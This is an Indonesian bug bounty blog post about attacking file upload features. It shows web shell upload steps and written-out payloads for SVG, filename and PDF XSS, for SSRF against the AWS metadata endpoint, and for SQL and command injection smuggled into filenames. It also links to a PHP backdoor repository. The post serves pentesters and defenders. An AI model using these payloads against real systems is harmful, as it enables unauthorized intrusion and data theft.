---
title: '[BUG BOUNTY] Unrestricted File Upload Vulnerability'
date: '2022-09-21T12:51:09+07:00'
lastmod: '2026-12-14T03:00:00+07:00'
url: /bug-bounty-unrestricted-file-upload/
author: Danang Avan Maulana
categories:
- Bug Bounty
- Infosec
- OWASP
tags:
- Bug Bounty
- File Uploads Attack
- Infosec
- OWASP Top 10
- Unrestricted File Upload
description: 'Berbagai serangan lewat fitur file upload yang saya temukan saat pentest dan bug hunting: RCE, XSS lewat SVG, nama file dan PDF, SSRF, hingga server-side injection.'
wp_id: 4295
cover:
  image: Unrestricted-File-Upload-Tegalsec.png
  alt: '[BUG BOUNTY] Unrestricted File Upload Vulnerability'
  relative: true
authors:
- dalpan
---

Kerentanan web tidak hanya SQL injection atau XSS, dan memasang firewall saja tidak otomatis membuat aplikasi aman. Setiap fitur perlu diperiksa sedetail mungkin, salah satunya fitur **file upload**.

#### Pengertian Unrestricted File Upload

*Unrestricted file upload* adalah kerentanan yang terjadi ketika file yang diunggah pengguna tidak diperiksa, difilter, atau dibersihkan dengan benar oleh sistem. Sebagai penetration tester, fitur upload termasuk yang paling saya sukai untuk diuji. Meskipun upload backdoor tidak selalu berhasil, dari berbagai kasus yang saya temui, banyak jenis file seperti `.svg`, `.gif`, dan `.pdf` tetap bisa dimanfaatkan untuk serangan lain dengan tingkat risiko yang berbeda-beda.

![](file-upload-mindmap.png-ce1291.webp)

*Sumber: File Upload Attacks, blog.yeswehack.com*

Mindmap di atas menggambarkan berbagai serangan yang mungkin terjadi pada fitur file upload. Saya tidak akan membahas semuanya, hanya risiko dan eksploitasi yang pernah saya temukan langsung saat penetration testing dan bug hunting.

#### Remote Code Execution

Risiko paling serius dari fitur upload adalah *remote code execution* (RCE). Cara yang paling umum adalah mengunggah web shell. Langkah umumnya:

- Siapkan file PHP sederhana untuk pembuktian, misalnya yang hanya menjalankan `whoami` atau mencetak `phpinfo()`.
- Unggah file tersebut ke target.
- Buka lokasi file yang terunggah, misalnya `https://target.com/files/shell.php`, untuk memastikan file bisa diakses.
- Jika bisa diakses dan dieksekusi, misalnya `https://target.com/files/shell.php?cmd=whoami`, RCE terbukti. Untuk bug bounty, berhenti di sini dan segera hapus file uji Anda.

Jika `.php` ditolak, coba berbagai teknik bypass seperti ekstensi alternatif (`.phtml`, `.php5`), mengubah `Content-Type`, atau *magic bytes*. Selengkapnya bisa dibaca di [How to Bypass File Upload Restrictions on Web Apps to Get a Shell « Null Byte :: WonderHowTo](https://null-byte.wonderhowto.com/how-to/bypass-file-upload-restrictions-web-apps-get-shell-0323454/#:~:text=How%20To%20Bypass%20File%20Upload%20Restrictions%20on%20Web,...%204%20Method%204%3A%20Other%20Bypass%20Techniques%20)

#### Cross Site Scripting (XSS)

Ada beberapa cara memicu XSS lewat fitur upload: mengunggah file SVG, HTML, atau PDF berbahaya, atau sekadar menjadikan nama file sebagai payload XSS.

**XSS lewat file SVG.** SVG adalah format gambar berbasis XML yang bisa memuat JavaScript. Jika aplikasi menerima SVG dan menyajikannya dari domain yang sama, file berikut bisa memicu XSS saat dibuka:

```
<?xml version="1.0" standalone="no"?>
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">

<svg version="1.1" baseProfile="full" xmlns="http://www.w3.org/2000/svg">
   <polygon id="triangle" points="0,0 0,50 50,0" fill="#009900" stroke="#004400"/>
   <script type="text/javascript">
      alert('Stored XSS by TegalSec\n' + document.domain);
   </script>
</svg>
```

**XSS lewat nama file.** Payload XSS bisa disisipkan sebagai nama file. Ketika aplikasi menampilkan nama file itu tanpa *escaping* yang benar, payload ikut dieksekusi.

![](xssfile-4e7650.png)

Bisa juga dengan meng-*intercept* request upload lalu mengubah nama filenya:

```
Original Request
----------------
POST /upload
Host: target.com
....
other headers
....filename=<script>alert(document.domain)</script>.png&data={file_content}
```

**Baca Juga :**

- [[BUG BOUNTY] GitLab CE/EE Remote Code Execution](/bug-bounty-gitlab-ce-ee-remote-code-excecution/)
- [[BUG BOUNTY] Security Misconfiguration to Sensitive Data Exposure](/bug-bounty-miss-configuration-to-sensitive-data-exposure/)
- [[BUG BOUNTY] XSS File Upload Vulnerability](/bug-bounty-xss-file-upload-vulnerability/)

Jika aplikasinya rentan, XSS akan tereksekusi. Berikut video kasus nyata XSS lewat nama file yang pernah saya temukan:

<iframe allowfullscreen="allowfullscreen" frameborder="0" height="400" loading="lazy" src="https://www.youtube.com/embed/JrJBqcvdPig" title="Stored XSS at Web Converter [Bug Bounty]" width="711"></iframe>

**XSS lewat file PDF.** Banyak aplikasi menerima PDF, misalnya untuk KYC atau lamaran kerja. File PDF bisa memuat JavaScript yang dijalankan oleh *PDF viewer* tertentu, misalnya PDF.js versi lama ([CVE-2024-4367](https://nvd.nist.gov/vuln/detail/CVE-2024-4367)). Jika PDF itu diproses di sisi server, misalnya dirender oleh *headless browser*, dalam beberapa kasus bisa berujung SSRF. Potongan struktur payload-nya kira-kira seperti ini:

```
/%PDF-1.4
1 0 obj
<<
  /FunctionType 4
  /Domain [(alert(document.domain)) 0]
  /Range [0 0]
  /Length 12
>>
```

![](export-3.png)

Contoh file payload lengkapnya bisa diunduh di <https://drive.google.com/file/d/1hl-LBAIAZmKVV3YM60JWSEVCA47K3DEZ/view?usp=sharing>

#### **Server Side Request Forgery (SSRF)**

*Server-side request forgery* (SSRF) adalah celah yang membuat server mengirim request ke alamat pilihan penyerang, termasuk alamat internal yang tidak bisa diakses dari luar. Fitur upload yang memproses file HTML atau SVG di sisi server (misalnya untuk membuat *thumbnail* atau PDF), atau yang menerima upload dari URL, bisa membuka celah SSRF.

**SSRF ke metadata AWS lewat upload file HTML:**

```
Malicious Code
--------------
<body>
    <iframe src="http://169.254.169.254/latest/meta-data/" width="500" height="500"></iframe>
</body>
```

Simpan payload di atas sebagai `file.html` lalu unggah. Jika server merender file itu (misalnya saat mengubahnya menjadi gambar atau PDF) dan servernya berjalan di AWS, isi endpoint metadata akan muncul di hasil render. Instance yang memakai IMDSv2 tidak rentan dengan cara ini karena endpoint-nya mewajibkan token.

Kumpulan payload SSRF: <https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Request%20Forgery>

#### Server Side Injection

Terakhir, fitur upload juga bisa dipakai untuk menguji *server-side injection* seperti SQL injection dan command injection.

Sama seperti XSS lewat nama file, jika server menyimpan atau memproses nama file tanpa sanitasi, misalnya memasukkannya ke query SQL atau perintah shell, payload di nama file bisa ikut dieksekusi. Contohnya:

```
Original Request
----------------
POST /upload
Host: target.com
....
other headers
....someparam=somecontent&filename=test.png&content={file_content}
```

Ubah nilai parameter `filename` dari `test.png` menjadi payload SQL injection atau command injection:

```
Modified Request - SQL Injection
----------------
POST /upload
Host: target.com
....
other headers
....someparam=somecontent&filename=sleep(10)-- -.png&content={file_content}

# If the defined sleep (response delay) is observed, the application vulnerable to SQL Injection. ====================================================================
Modified Request - Command Injection
----------------
POST /upload
Host: target.com
....
other headers
....someparam=somecontent&filename=; sleep 10;.png&content={file_content}

# If the defined sleep (response delay) is observed, the application vulnerable to Command Injection.
```

#### Tools & Extensions

- File Upload Traverser: <https://github.com/portswigger/file-upload-traverser>
- Upload Scanner: <https://github.com/portswigger/upload-scanner>
- Fuxploider: <https://github.com/almandin/fuxploider>
- PHP Backdoor : <https://github.com/tegal1337/Shelly>

#### Referensi

- [Unrestricted File Upload | OWASP Foundation](https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload)
- [File uploads | Web Security Academy (portswigger.net)](https://portswigger.net/web-security/file-upload)
- [File Upload Attacks (Part 1) – Global Bug Bounty Platform (yeswehack.com)](https://blog.yeswehack.com/yeswerhackers/exploitation/file-upload-attacks-part-1/)
- [What is Remote Code Execution (RCE)? – GeeksforGeeks](https://www.geeksforgeeks.org/what-is-remote-code-execution-rce/)
- [How to Bypass File Upload Restrictions on Web Apps to Get a Shell « Null Byte :: WonderHowTo](https://null-byte.wonderhowto.com/how-to/bypass-file-upload-restrictions-web-apps-get-shell-0323454/#:~:text=How%20To%20Bypass%20File%20Upload%20Restrictions%20on%20Web,...%204%20Method%204%3A%20Other%20Bypass%20Techniques%20)
